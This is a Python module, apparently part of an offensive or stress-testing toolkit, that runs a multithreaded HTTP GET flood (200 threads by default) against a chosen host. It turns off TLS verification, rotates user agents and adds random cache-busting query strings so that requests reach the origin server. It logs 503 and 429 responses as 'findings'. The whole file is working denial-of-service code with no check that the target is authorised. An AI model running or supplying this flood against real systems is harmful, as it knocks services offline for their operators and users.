import http.client, random, ssl, threading, time, uuid
from urllib.parse import urlparse
from core.colors import Colors
from modules.user_agents import random_ua

class DOSHTTP:
    def __init__(self, engine, target, threads=200, vector="get"):
        self.e, self.target, self.threads, self.vector = engine, target, int(threads), vector
        p = urlparse(target if "://" in target else "https://" + target)
        self.scheme, self.host, self.port, self.path = p.scheme or "https", p.hostname or target, p.port or (443 if (p.scheme or "https")=="https" else 80), p.path or "/"
        self.stop_event = threading.Event(); self.counts = {"200":0,"403":0,"429":0,"503":0,"err":0}; self.lock = threading.Lock()
    def run(self):
        Colors.info(f"HTTP flood {self.vector} {self.threads} threads — Ctrl+C to stop")
        ws = [threading.Thread(target=self._w, daemon=True) for _ in range(self.threads)]
        [w.start() for w in ws]
        try:
            while any(w.is_alive() for w in ws): time.sleep(0.5)
        except KeyboardInterrupt:
            print(); Colors.info("stopping HTTP flood")
        finally:
            self.stop_event.set(); [w.join(timeout=2) for w in ws]
        tot = sum(self.counts.values())
        Colors.info(f"done — total {tot:,} | 200:{self.counts['200']} 403:{self.counts['403']} 429:{self.counts['429']} 503:{self.counts['503']} err:{self.counts['err']}")
        self.e.extra_blocks["dos_http"] = {"target": self.target, "vector": self.vector, "threads": self.threads, "counts": self.counts}
        if self.counts["503"]:
            self.e.find(title="Origin degraded under HTTP flood", severity="high", module="dos_http", target=self.target, description=f"503 responses: {self.counts['503']}")
        elif self.counts["429"]:
            self.e.find(title="Rate limiting triggered", severity="medium", module="dos_http", target=self.target, description=f"429 responses: {self.counts['429']}")
    def _w(self):
        while not self.stop_event.is_set():
            c = None
            try:
                if self.scheme == "https":
                    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
                    c = http.client.HTTPSConnection(self.host, self.port, timeout=5, context=ctx)
                else:
                    c = http.client.HTTPConnection(self.host, self.port, timeout=5)
                sep = "&" if "?" in self.path else "?"
                path = f"{self.path}{sep}_r={uuid.uuid4().hex[:8]}"
                c.request("GET", path, headers={"User-Agent": random_ua(), "Cache-Control":"no-cache"})
                r = c.getresponse(); r.read(256)
                k = str(r.status) if str(r.status) in ("200","403","429","503") else "err"
                with self.lock: self.counts[k] += 1
            except Exception:
                with self.lock: self.counts["err"] += 1
            finally:
                if c:
                    try: c.close()
                    except Exception: pass
